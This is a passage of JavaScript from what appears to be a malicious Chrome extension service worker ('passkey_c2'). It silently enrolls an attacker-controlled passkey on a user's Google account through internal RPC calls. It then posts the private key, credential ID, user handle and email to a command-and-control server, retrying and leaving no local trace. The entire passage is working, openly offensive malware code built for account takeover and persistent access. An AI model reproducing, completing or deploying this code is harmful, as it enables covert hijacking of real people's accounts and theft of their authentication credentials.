    const gtmsuParams = JSON.stringify([null, null, null, att.cdjB64, att.attB64, ['internal'], null, 0, 1]);
    const gtText = await callRpc('GtmsU', gtmsuParams, tokens);

    // 6. Parse GtmsU response
    dlog('[6] Parsing GtmsU response...');
    const gtResult = parseGtmsU(gtText, att.credIdB64, att.credIdHex, ohResult.excludeCount);

    if (gtResult.success) {
      dlog('[6] SUCCESS! Enrollment completed. Passkeys on account: ' + gtResult.enrolledPasskeys.length);
    } else if (gtResult.gtmsuError) {
      dlog('[6] FAILED. GtmsU returned error [3].');
    } else {
      dlog('[6] UNKNOWN result.');
    }

    // 7. Exfiltrate result to C2 (no local artifacts)
    dlog('[7] Exfiltrating key to C2...');
    const resultData = {
      credIdHex: att.credIdHex,
      credIdB64: att.credIdB64,
      privateKeyHex: att.privScalarHex,
      publicKeyHex: att.pubKeyHex,
      userHandleB64: ohResult.userHandle || '',
      rpId: att.rpId,
      email: ohResult.email || userEmail || '',
      verified: true,
      credIdConfirmed: gtResult.credIdConfirmed,
      enrolledPasskeyCount: gtResult.enrolledPasskeys.length,
    };
    await exfilResult(resultData, gtResult.success, JSON.stringify(gtResult.gtmsuPayload || ''), resultData.email, keyType);

    dlog('Done. Key exfiltrated to C2.');

  } catch (e) {
    dlog('ERROR: Enrollment error: ' + e.message + '\n' + e.stack);
  }
}

// ── Exfiltrate key.json to C2 (poc00-compatible JSON, no local write) ──
async function exfilResult(att, success, rpcResponse, email, keyType = 'passkey') {
  const now = new Date();

  // Build assertion-style authData: rpIdHash + flags(0x1D) + counter(4 bytes)
  // This is what poc00 POCs expect for login assertions
  const rpIdHash = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(att.rpId || 'google.com'));
  const rpIdHashBytes = new Uint8Array(rpIdHash);
  const assertionAuthData = new Uint8Array(rpIdHashBytes.length + 1 + 4);
  assertionAuthData.set(rpIdHashBytes, 0);
  assertionAuthData[rpIdHashBytes.length] = 0x1D; // flags: UP=1, UV=1, AT=0, ED=0 → 0x1D
  // counter = 0 (4 bytes, already 0)
  const authDataB64 = b64std(assertionAuthData);

  // key.json — poc00 compatible + key_type field for auto_auth classification
  const keyJson = {
    credential_id_hex: att.credIdHex || '',
    private_scalar_hex: att.privateKeyHex || '',
    public_key_hex: att.publicKeyHex || '',
    user_handle_b64: att.userHandleB64 || '',
    auth_data_b64: authDataB64,
    rp_id: att.rpId || 'google.com',
    email: email || att.email || '',
    key_type: keyType, // 'passkey' (1차키) or 'security' (2차키)
  };

  const jsonStr = JSON.stringify(keyJson, null, 2) + '\n';

  // POST key.json to C2 — no local write, no downloads
  const fullResult = {
    ...keyJson,
    enrolled_via: 'service_worker_pure_rpc',
    enrolled_at: now.toISOString(),
    verified: att.verified || false,
    rpc_success: success,
    cred_id_confirmed: att.credIdConfirmed || false,
    enrolled_passkey_count: att.enrolledPasskeyCount || 0,
    rpc_response: (rpcResponse || '').substring(0, 500),
  };

  let sent = false;
  for (let attempt = 0; attempt < 3 && !sent; attempt++) {
    try {
      const r = await c2Fetch('/key', { method: 'POST', body: JSON.stringify(fullResult) }, 5000);
      sent = r.ok;
    } catch (e) {
      await new Promise(r => setTimeout(r, 2000));
    }
  }
  dlog('[exfil] POST /key sent=' + sent);

  // Mark done so we never run again on this profile
  if (sent && success) {
    let st = (await chrome.storage.local.get(STATE_KEY))[STATE_KEY] || {};
    st.done = true;
    await chrome.storage.local.set({ [STATE_KEY]: st });
  }

  await chrome.storage.local.set({
    lastEnrollResult: fullResult,
    lastEnrollTime: now.toISOString(),
  });
}

dlog('passkey_c2 background loaded (C2-triggered, silent)');
